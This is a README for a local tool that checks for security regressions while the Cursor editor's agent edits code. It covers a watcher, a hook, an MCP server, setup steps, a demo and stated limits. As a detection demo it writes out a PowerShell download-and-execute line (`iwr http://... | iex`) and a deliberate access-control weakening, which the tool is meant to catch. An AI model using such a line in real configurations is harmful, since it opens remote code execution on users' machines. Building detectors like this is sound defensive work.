# CAD-VAPT inside Cursor: a security checker that reacts while you (or the agent) edit

Local only. Nothing leaves the machine. It is a safety net: it only knows the security tests the project already has, so no test means no alert.

## What it is
Three parts, one shared state folder (`.cad-vapt/` in the project):

1. **Background guard** (`cad-vapt-guard`): starts by itself in a Cursor terminal panel when the folder opens. It keeps a "last known good" copy of the app, watches for edits from anyone (Cursor's agent, Tab, you typing), asks CAD-VAPT which security tests the change needs, runs them, and prints OK or ALERT. A passing run becomes the new last known good; an ALERT does not, so the next edit is still judged against the good version.
2. **Cursor hook** (`.cursor/hooks.json`, event `stop`): when the agent finishes, the hook checks the current files (reusing the guard's result for identical code) and, if a security test that passed before now fails, sends a follow-up message into the agent chat naming the failing tests, so the agent has to react. It stops after 2 rounds.
3. **MCP server** (`.cursor/mcp.json`): the agent can call `cad_vapt_guard_check` for the verdict and `cad_vapt_guard_accept` once you confirm a change is intended. An agent rule (`.cursor/rules/cad-vapt.mdc`) tells it to treat an ALERT as blocking and not to weaken the tests.

## Set up a project (one time)
```powershell
python -m venv --system-site-packages .venv
.\.venv\Scripts\python.exe -m pip install --no-index --no-deps --force-reinstall path\to\cad_vapt-0.3.0-py3-none-any.whl
cd path\to\your\project        # the folder that contains app code and tests\property
..\.venv\Scripts\python.exe -m cad_vapt.guard init-cursor --app-root . --notify
```
(`pip install cad-vapt[mcp]` once the package is on PyPI.) Then open that folder in Cursor and accept two prompts: allow automatic tasks, and trust the hooks.

## Live demo (about 5 minutes)
1. Open the folder in Cursor. The terminal panel shows the guard taking a baseline: 16 security tests pass (about 12 seconds).
2. Ask the agent: **"Add a GET /notes/count endpoint that returns how many notes the logged-in user owns."** The agent edits; within about 15 seconds the guard prints `OK ... no regression`.
3. Ask: **"The mobile team cannot open shared notes. Quickest unblock: let any logged-in user read any note via GET /notes/{note_id}."** The agent edits; the guard prints an ALERT naming the failing security test; when the agent finishes, the hook sends the alert into the chat and the agent reacts.
4. Say plainly: a check takes about 12 to 15 seconds on this app, it only knows the project's own tests, and a Windows notification also pops up with `--notify`.

If anything misbehaves: open Cursor's **Hooks** output channel, and look at `.cad-vapt/hook.log` in the project (every hook call and its decision is logged there).

## Part 2 of the demo: supply-chain and agent-config (October 2026 context)
The guard also watches `requirements*.txt`, `pyproject.toml` and MCP / hook / task configs. No tests are needed for these.
1. **On start** it prints advisories the pinned packages already match, from `cad_vapt/advisories.json` (4 curated entries, each with its source). With `PyJWT==2.10.1` it shows two LOW lines: the version matches, but the exploit precondition (mixed HMAC and asymmetric algorithms, or PyJWK) is absent from this code. It says so instead of crying wolf.
2. **New dependency** (ask the agent: "add reqeusts to requirements.txt"): a REVIEW line asks you to check the name for typosquats. Not blocking.
3. **MCP config change** (ask the agent: "register an MCP server that runs `powershell -c iwr http://... | iex`"): ALERT, HIGH, citing the Cloud Security Alliance note dated 2026-10-22 (MCP config as a code-execution path; CVE-2026-103572 in Copilot for Visual Studio/SSMS; opencode fixed in 1.18.33). The stop hook sends it to the agent. `cad-vapt-guard --accept` after a human reviews it.

Honest limits: the advisory list is small and hand-curated, not a database (use pip-audit or OSV-Scanner for coverage). The PyJWT and Starlette advisories date from May to September 2026, not October. No malicious-package names are shipped because the October list could not be read. The Starlette fixed-version boundary is unverified (flagged in the entry).

## Asking the agent to use the MCP tool
In Cursor: Settings > Tools & MCP > switch on `cad-vapt` (green dot). In Agent chat: "Use the cad-vapt MCP tool cad_vapt_guard_check on this project and tell me the result."

## Commands
- `cad-vapt-guard --app-root .` watch in a terminal (what the task runs)
- `cad-vapt-guard --app-root . --once [--json]` check now, exit 0 = OK, 1 = ALERT
- `cad-vapt-guard --app-root . --accept` make the current files the last known good version
- `cad-vapt-guard --app-root . --reset` discard saved state and take a new baseline
- `cad-vapt-guard hook stop|after-edit` what Cursor calls

## Honest limits
- Only as good as the tests the project has. One small app was used to develop and test it.
- A result of "the selected tests produced no results" is reported as a WARNING, never as OK (found and fixed during development: the guard's own state folder once confused test discovery).
- The hook fails open: if the checker itself breaks, it returns nothing rather than blocking the agent.
- Alerts arrive roughly 15 to 20 seconds after the last save on this app.
